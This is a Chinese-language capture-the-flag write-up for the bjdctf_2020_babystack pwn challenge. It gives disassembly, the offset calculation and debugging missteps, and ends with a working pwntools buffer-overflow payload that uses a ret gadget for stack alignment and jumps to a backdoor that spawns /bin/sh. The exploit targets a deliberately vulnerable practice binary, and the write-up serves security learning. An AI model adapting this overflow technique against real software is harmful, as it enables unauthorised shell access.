# 09 bjd（bjdctf_2020_babystack）

> flag：`CTF2{d4244cb4-105a-4f62-a40d-6235a40e7f56}`

## 考点
**`read` 的长度由「用户自己输入的数字」决定** + **`ret` gadget 做栈对齐**。

## 题目信息
```
Arch:    amd64-64-little
RELRO:   Partial RELRO
Stack:   No canary found
NX:      NX enabled
PIE:     No PIE (0x400000)
```

## 后门
```
00000000004006e6 <backdoor>:
 4006ea: mov $0x400858,%edi      ← "/bin/sh"
 4006ef: call 400590 <system@plt>
```
`backdoor()` = `system("/bin/sh")`。

## 偏移
```asm
400703: sub  $0x10,%rsp        ← 栈帧 0x10
40073f: movl $0x0,-0x4(%rbp)   ← 存用户输入的数字 n
4007b3: lea  -0x10(%rbp),%rax  ← buf = rbp-0x10
4007c0: call read@plt          ← read(0, buf, n)
```
**偏移 = 0x10 + 8 = 24。**

## 卡在哪
1. `P64` 写成大写 → `NameError: name 'P64' is not defined`
2. `b'24'` 不是 24 个 A，是「字符 2」和「字符 4」两个字节，必须 `b"A"*24`
3. 第一次只发了 payload，没发那个「长度数字」，`read` 只读很短 → 打不通

## 怎么想通
### ① `read` 的第三个参数是变量，不是常量
```asm
lea -0x4(%rbp),%rax ; mov %rax,%rsi ; scanf   ← 先读一个数 n
...
mov -0x4(%rbp),%edx ; call read               ← read(0, buf, n)
```
**`n` 由我们决定，所以先发一个很大的数（如 `114514`），它才肯读满。**

**这是出题人主动把「能写多长」的钥匙交给你。**

### ② 为什么要垫一个 `ret`
进 `backdoor` 后它要 `call system`：`movaps` 要求 16 字节对齐，不垫就 `-11`。

**反证：07 `ret2text` 没垫也通了** —— 所以垫 `ret` 的原因不是「为了调 `/bin/sh`」，而是**那条 `movaps`**。

## payload
```python
p.sendline(b'114514')                      # ① 先给长度，让 read 放开限制
payload = b"A"*24 + p64(0x400561) + p64(0x4006e6)
p.sendline(payload)
p.interactive()
```

| 格 | 内容 | 作用 |
|---|---|---|
| 24 字节 A | 填满 buf + saved rbp | — |
| `0x400561` | `_init` 里的 `ret` | 栈对齐（多弹 8 字节） |
| `0x4006e6` | `backdoor` | `system("/bin/sh")` |

## 一句话记法
> **看到 `read(0, buf, 变量)`，先读代码确认那个变量谁写的。**
> **是我们写的，就往大了写。**
